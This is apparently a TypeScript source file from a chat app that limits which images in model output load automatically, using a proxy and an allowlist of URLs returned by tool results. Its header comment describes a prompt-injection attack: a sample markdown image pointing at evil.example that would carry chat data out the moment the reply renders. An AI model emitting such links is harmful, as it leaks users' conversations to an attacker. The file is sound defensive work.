/**
 * Image sources that model output (markdown and widget payloads) may load.
 *
 * A remote image loads as soon as the reply renders, so a prompt injection
 * could make the model emit `![](https://evil.example/?d=<chat data>)` and
 * leak data without a click. So model output loads on its own only:
 *
 * - inline `data:image/` URIs (nothing is fetched);
 * - same-origin images (attachments, coding screenshots), which come in as
 *   path-relative URLs that streamdown allows on its own;
 * - remote images that the reply's own tool results returned (a fetched
 *   page's images, a search result's thumbnail), and only through Chatty's
 *   `/api/image` proxy. Those URLs were fixed before the model wrote a word,
 *   so it can't have put chat data into them: the server records them per
 *   user when the tool runs, and the proxy serves nothing else (a URL the
 *   model made up, or changed by one character, is a 404). The proxy also
 *   keeps the user's IP address and browser away from the image's host;
 * - remote images on a host the user chose to trust (from an image's
 *   placeholder), also only through the proxy. That URL may be the model's
 *   own, so only that host's operator could read what it carries; the proxy
 *   refuses redirects off the host.
 *
 * Anything else stays click-to-load (the Image component) or blocked
 * (markdown).
 */
import type { ToolResultScope } from '$lib/openui/tool-results.js';

export const ALLOWED_IMAGE_PREFIXES = ['data:image/'];

/** Where the image proxy lives; see `routes/api/image/+server.ts`. */
export const IMAGE_PROXY_PATH = '/api/image';

/** Longest image URL the proxy records or serves. */
export const MAX_IMAGE_URL_LENGTH = 2048;

const SAME_SITE = 'https://same-site.invalid';

/**
 * Where a URL that looks like a path really leads, when that is another site: browsers read
 * `/\evil.example` and `/<tab>/evil.example` as `//evil.example`. Null for anything else
 * (real paths, and absolute URLs, which say where they go).
 */
export function disguisedRemoteUrl(url: string): string | null {
	if (URL.canParse(url) || !URL.canParse(url, SAME_SITE)) return null;
	const resolved = new URL(url, SAME_SITE);
	return resolved.origin === SAME_SITE ? null : resolved.href;
}

/** `v` if it is an inline data:image URI, else null. */
export function inlineImageUrl(v: unknown): string | null {
	if (typeof v !== 'string') return null;
	const s = v.trim();
	return /^data:image\//i.test(s) ? s : null;
}

/**
 * The form an image URL is recorded and looked up in: an absolute http(s) URL
 * without credentials or fragment, as `URL` serializes it. Null for anything
 * else, or when it's too long.
 */
export function normalizeImageUrl(v: unknown): string | null {
	if (typeof v !== 'string') return null;
	const s = v.trim();
	if (!/^https?:\/\//i.test(s) || !URL.canParse(s)) return null;
	const url = new URL(s);
	if (url.username || url.password) return null;
	url.hash = '';
	return url.href.length <= MAX_IMAGE_URL_LENGTH ? url.href : null;
}

/** The proxy URL for a remote image, or null when `v` isn't one it could serve. */
export function proxiedImageUrl(v: unknown): string | null {
	const url = normalizeImageUrl(v);
	return url ? `${IMAGE_PROXY_PATH}?url=${encodeURIComponent(url)}` : null;
}

const rec = (v: unknown): Record<string, unknown> | null =>
	typeof v === 'object' && v !== null && !Array.isArray(v) ? (v as Record<string, unknown>) : null;

/** A tool output's text as one string (text parts, then structured content); built once per output. */
const outputTexts = new WeakMap<object, string>();
function outputText(output: object): string {
	let cached = outputTexts.get(output);
	if (cached !== undefined) return cached;
	const result = rec(output);
	if (result && Array.isArray(result.content)) {
		const texts = result.content
			.map((item) => rec(item)?.text)
			.filter((t) => typeof t === 'string');
		cached = [...texts, JSON.stringify(result.structuredContent ?? null)].join('\n');
	} else {
		cached = JSON.stringify(output);
	}
	outputTexts.set(output, cached);
	return cached;
}

/**
 * Whether one of the reply's finished tool results, or one from an earlier message in the
 * conversation, contains `url` verbatim.
 */
export function toolResultsMention(
	scope: ToolResultScope | null | undefined,
	url: string
): boolean {
	if (!scope || !url) return false;
	for (const raw of [...scope.parts, ...(scope.earlier ?? [])]) {
		const part = rec(raw);
		if (!part || part.state !== 'output-available') continue;
		const isTool =
			part.type === 'dynamic-tool' ||
			(typeof part.type === 'string' && part.type.startsWith('tool-'));
		if (!isTool || typeof part.output !== 'object' || part.output === null) continue;
		if (outputText(part.output).includes(url)) return true;
	}
	return false;
}

/**
 * The proxy URL that shows a remote image without a click: when `src` is an
 * http(s) URL that one of the conversation's tool results returned, or one on
 * a host in `trustedHosts`. Null otherwise. The proxy has the last word: it
 * serves only URLs the server recorded from this user's tool calls, and
 * images on the hosts this user trusts.
 */
export function autoImageUrl(
	src: unknown,
	scope: ToolResultScope | null | undefined,
	trustedHosts: readonly string[] = []
): string | null {
	if (typeof src !== 'string') return null;
	const raw = src.trim();
	const url = normalizeImageUrl(raw);
	if (!url) return null;
	if (trustedHosts.includes(new URL(url).hostname)) return proxiedImageUrl(url);
	if (!scope) return null;
	return toolResultsMention(scope, raw) || toolResultsMention(scope, url)
		? proxiedImageUrl(url)
		: null;
}
